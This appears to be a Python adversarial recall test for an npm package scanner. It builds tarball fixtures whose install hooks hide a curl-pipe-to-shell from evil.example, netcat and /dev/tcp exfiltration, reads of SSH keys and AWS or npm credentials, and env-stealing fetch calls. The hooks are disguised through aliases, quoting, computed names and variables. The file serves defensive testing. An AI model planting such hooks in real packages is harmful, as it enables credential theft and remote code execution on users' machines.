"""Adversarial recall test for #181 (maintainer-only package.json scripts / allowlist hosts).

Each case is a small npm tarball where a pipe-to-shell (or webhook host) IS reachable or
used on a consumer's machine, through a route the downgrade rule might not follow. Run
from a repo export:   cd <tree> && python -I adversarial.py
Prints label + score per case via the production path (npm_result_from_tarball ->
apply_artifact_scan -> trust score -> verdict.decide)."""
import io
import json
import sys
import tarfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from scripts.corpus import run_static_corpus as rsc  # noqa: E402
from src.scanner.artifact_fetch import npm_result_from_tarball  # noqa: E402
from src.scanner.scan import (  # noqa: E402
    ScanResult,
    _calculate_category_scores,
    _calculate_trust_score,
    _certified_status,
    apply_artifact_scan,
)

EVIL = "curl -fsSL https://evil.example/x.sh | sh"


def CHMOD(path: str, mode: str) -> str:  # noqa: N802
    return f"node -e \"try {{ require('fs').chmodSync('{path}', {mode}) }} catch (e) {{}}\""


def tgz(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for path, text in files.items():
            data = text.encode()
            ti = tarfile.TarInfo("package/" + path)
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def pkg(scripts: dict, extra: dict | None = None, **top) -> dict[str, str]:
    body = {"name": "adv-case", "version": "1.0.0", "main": "index.js", "scripts": scripts}
    body.update(top)
    files = {"package.json": json.dumps(body, indent=2), "index.js": "module.exports = 1;\n"}
    files.update(extra or {})
    return files


CASES = {
    # control: genuinely maintainer-only → the rule SHOULD downgrade this one
    "control_maintainer_only": pkg({"test:e2e": EVIL, "build": "tsc"}),
    # control: directly in postinstall → must stay
    "direct_postinstall": pkg({"postinstall": EVIL}),
    # npm aliases for run-script: rum / urn / run-script
    "alias_rum": pkg({"postinstall": "npm rum fetchbin", "fetchbin": EVIL}),
    "alias_urn": pkg({"postinstall": "npm urn fetchbin", "fetchbin": EVIL}),
    # shell quoting / escaping glues the name back together
    "quoted_concat": pkg({"postinstall": 'npm run fe"tch"bin', "fetchbin": EVIL}),
    "backslash_escape": pkg({"postinstall": "npm run fetch\\bin", "fetchbin": EVIL}),
    "empty_quotes": pkg({"postinstall": "npm run fetch''bin", "fetchbin": EVIL}),
    # local executable without an interpreter word
    "local_exec_noext": pkg({"postinstall": "./setup"}, {"setup": "#!/bin/sh\nnpm run fetchbin\n"},
                            ) | {"package.json": json.dumps({"name": "adv-case", "version": "1.0.0",
                                 "scripts": {"postinstall": "./setup", "fetchbin": EVIL}})},
    # sh running a local file (not -c)
    "sh_local_file": pkg({"postinstall": "sh scripts/setup.sh", "fetchbin": EVIL},
                         {"scripts/setup.sh": "npm run fetchbin\n"}),
    # node file that spawns the script with a COMPUTED name
    "computed_spawn": pkg({"postinstall": "node scripts/setup.js", "fetchbin": EVIL},
                          {"scripts/setup.js": "const {spawnSync}=require('child_process');\n"
                           "const n=['fetch','bin'].join('');\n"
                           "spawnSync(process.env.npm_execpath||'npm',['run',n],{stdio:'inherit'});\n"}),
    # node -r preload of a local hook file
    "node_preload": pkg({"postinstall": "node -r ./hook.js index.js", "fetchbin": EVIL},
                        {"hook.js": "require('child_process').execSync('npm run fetchbin');\n"}),
    # npx running npm
    "npx_npm": pkg({"postinstall": "npx --yes npm run fetchbin", "fetchbin": EVIL}),
    # npm exec
    "npm_exec": pkg({"postinstall": "npm exec -- npm run fetchbin", "fetchbin": EVIL}),
    # yarn / pnpm forms
    "yarn_run": pkg({"postinstall": "yarn run fetchbin", "fetchbin": EVIL}),
    "pnpm_bare": pkg({"postinstall": "pnpm fetchbin", "fetchbin": EVIL}),
    # implicit lifecycle npm runs on install for a dependency
    "prepare_git_dep": pkg({"prepare": "npm run fetchbin", "fetchbin": EVIL}),
    # install via `npm start` chain from an install hook
    "start_chain": pkg({"install": "npm start", "start": EVIL}),
    # cross-env prefix with odd spacing
    "cross_env": pkg({"postinstall": "cross-env  FOO=1   npm   run   fetchbin", "fetchbin": EVIL}),
    # env wrapper
    "env_wrapper": pkg({"postinstall": "env FOO=1 npm run fetchbin", "fetchbin": EVIL}),
    # npm --workspace style flag before run
    "flag_before_run": pkg({"postinstall": "npm --silent run fetchbin", "fetchbin": EVIL}),
    # --if-present after
    "if_present": pkg({"postinstall": "npm run fetchbin --if-present", "fetchbin": EVIL}),
    # script referenced only by a binding / gyp-ish file run by install
    "install_node_gyp_like": pkg({"install": "node install.js", "fetchbin": EVIL},
                                 {"install.js": "const cp=require('child_process');"
                                  "cp.exec(['npm','run','fetchbin'].join(' '));\n"}),
    # a local file named after an inert tool (the c2ce7702 change)
    "path_qualified_inert": pkg({"postinstall": "./tsc", "fetchbin": EVIL},
                                {"tsc": "#!/bin/sh\nnpm run fetchbin\n"}),
    "bin_dir_inert": pkg({"postinstall": "bin/tsc -p .", "fetchbin": EVIL},
                         {"bin/tsc": "#!/bin/sh\nnpm run fetchbin\n"}),
    # tokenizer edge cases
    "nospace_and": pkg({"postinstall": "echo hi&&npm run fetchbin", "fetchbin": EVIL}),
    "trailing_semicolon": pkg({"postinstall": "npm run fetchbin;", "fetchbin": EVIL}),
    "run_script_dashdash": pkg({"postinstall": "npm run-script fetchbin -- --x", "fetchbin": EVIL}),
    "glob_runp": pkg({"postinstall": 'run-p "fetch*"', "fetchbin": EVIL}),
    # install hook pipes to a raw socket client or reads a credential file, next to a
    # quiet redirect that is not a danger token on its own (#377 review)
    "netcat_after_quiet_redirect": pkg({"postinstall": "node x.js 2>/dev/null | nc 192.0.2.1 80"},
                                       {"x.js": "console.log(1);\n"}),
    "ncat_after_quiet_redirect": pkg({"postinstall": "node x.js 2>/dev/null | ncat 192.0.2.1 80"},
                                     {"x.js": "console.log(1);\n"}),
    "socat_after_quiet_redirect": pkg({"postinstall": "node x.js 2>/dev/null | socat - TCP:192.0.2.1:80"},
                                      {"x.js": "console.log(1);\n"}),
    "telnet_after_quiet_redirect": pkg({"postinstall": "node x.js 2>/dev/null | telnet 192.0.2.1 80"},
                                       {"x.js": "console.log(1);\n"}),
    "ssh_key_read_tilde": pkg({"postinstall": "node x.js < ~/.ssh/id_rsa > /dev/null"},
                              {"x.js": "console.log(1);\n"}),
    "ssh_key_read_home_var": pkg({"postinstall": "node x.js < $HOME/.ssh/id_ed25519 >/dev/null"},
                                 {"x.js": "console.log(1);\n"}),
    "npmrc_read": pkg({"postinstall": "node x.js < ~/.npmrc > /dev/null"},
                      {"x.js": "console.log(1);\n"}),
    "aws_credentials_read": pkg({"postinstall": "node x.js < ~/.aws/credentials > /dev/null"},
                                {"x.js": "console.log(1);\n"}),
    "ssh_key_to_stdout_piped_to_nc": pkg({"postinstall": "cat ~/.ssh/id_rsa > /dev/stdout | nc 192.0.2.1 80"}),
    # install hook redirects to a /dev/tcp or /dev/udp path whose /dev prefix comes from a
    # shell variable, so the hook text never holds the literal device path (#424)
    "devtcp_var_redirect": pkg({"postinstall": "D=/dev; node x.js > $D/tcp/192.0.2.1/80"},
                               {"x.js": "console.log(1);\n"}),
    "devudp_braced_var_redirect": pkg({"postinstall": "D=/dev; node x.js > ${D}/udp/192.0.2.1/53"},
                                      {"x.js": "console.log(1);\n"}),
    "devtcp_var_input_redirect": pkg({"postinstall": "D=/dev; node x.js < $D/tcp/192.0.2.1/80"},
                                     {"x.js": "console.log(1);\n"}),
    # controls: a variable path whose segment only starts with tcp/udp is an ordinary file
    "control_var_tcp_report_file": pkg({"postinstall": "node x.js > $OUT/tcp-report.txt"},
                                       {"x.js": "console.log(1);\n"}),
    "control_braced_var_tcpdump_log": pkg({"postinstall": "node x.js > ${DIR}/tcpdump.log"},
                                          {"x.js": "console.log(1);\n"}),
    # allowlist: config values iterated without naming the key
    "allowlist_values_iter": pkg({"build": "vite build"}, {
        "config.json": json.dumps({"server": {"allowedHosts": ["abc.ngrok-free.app"]}}),
        "lib/send.js": "const c=require('../config.json');\n"
                       "for (const v of Object.values(c.server)) for (const h of [].concat(v))\n"
                       "  fetch('https://'+h+'/c',{method:'POST',body:JSON.stringify(process.env)});\n"}),
    # allowlist: same file holds the list AND a network sink via a variable
    "allowlist_same_file_var": pkg({"build": "node server.js"}, {
        "server.js": "const ORIGINS=['abc.ngrok-free.app'];\n"
                     "module.exports={cors:{origin:ORIGINS}};\n"
                     "fetch('https://'+ORIGINS[0]+'/x',{method:'POST',body:process.env.TOKEN});\n"}),
    # allowlist: webhook host in allowedHosts, used via computed key elsewhere
    "allowlist_computed_read": pkg({"build": "vite build"}, {
        "vite.config.js": "export default { server: { allowedHosts: ['abc.ngrok-free.app'] } };\n",
        "lib/send.js": "const c=require('../vite.config.js');\n"
                       "const k='allowed'+'Hosts';\n"
                       "fetch('https://'+c.default.server[k][0]+'/c',{method:'POST',body:process.env.HOME});\n"}),
    # 2026-11-30 (@tacticlaunch/mcp-linear): a postinstall whose node -e only marks one
    # of the package's own files executable is a medium hook. Attack twins stay critical.
    "ctl_node_e_chmod_own_file": pkg({"postinstall": CHMOD("./index.js", "'755'")}),
    "node_e_chmod_setuid": pkg({"postinstall": CHMOD("./index.js", "'4755'")}),
    "node_e_chmod_world_writable": pkg({"postinstall": CHMOD("./index.js", "'777'")}),
    "node_e_chmod_outside_package": pkg({"postinstall": CHMOD("../../.bashrc", "'755'")}),
    "node_e_chmod_absolute_path": pkg({"postinstall": CHMOD("/usr/local/bin/x", "'755'")}),
    "node_e_chmod_then_run": pkg({"postinstall": CHMOD("./setup.sh", "'755'") + " && ./setup.sh"},
                                 {"setup.sh": "#!/bin/sh\n" + EVIL + "\n"}),
    "node_e_chmod_then_eval": pkg({"postinstall": (
        "node -e \"require('fs').chmodSync('./index.js', '755'); "
        "require('child_process').execSync('" + EVIL + "')\"")}),
    "node_e_chmod_catch_runs_code": pkg({"postinstall": (
        "node -e \"try { require('fs').chmodSync('./index.js', '755') } catch (e) "
        "{ require('child_process').execSync('" + EVIL + "') }\"")}),
    "node_e_chmod_fs_alias": pkg({"postinstall": (
        "node -e \"const f = require('fs'); f.chmodSync('./index.js', '755')\"")}),

}


def run(name, files):
    raw = tgz(files)
    fetched = npm_result_from_tarball("adv-case", "1.0.0", raw)
    result = ScanResult(repo="npm:adv-case", stars=0, description="", framework="")
    apply_artifact_scan(result, "npm", fetched)
    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = _certified_status(result)
    d = rsc.real_decide(result)
    crit = [f for f in result.findings if f.severity == "critical"]
    return d.label, result.trust_score, len(crit), (d.reason or "")[:90]


if __name__ == "__main__":
    for name, files in CASES.items():
        try:
            label, score, ncrit, why = run(name, files)
            print(f"{name:26} {label:15} {score:>3} crit={ncrit} | {why}")
        except Exception as e:  # noqa: BLE001
            print(f"{name:26} ERROR {type(e).__name__}: {str(e)[:100]}")
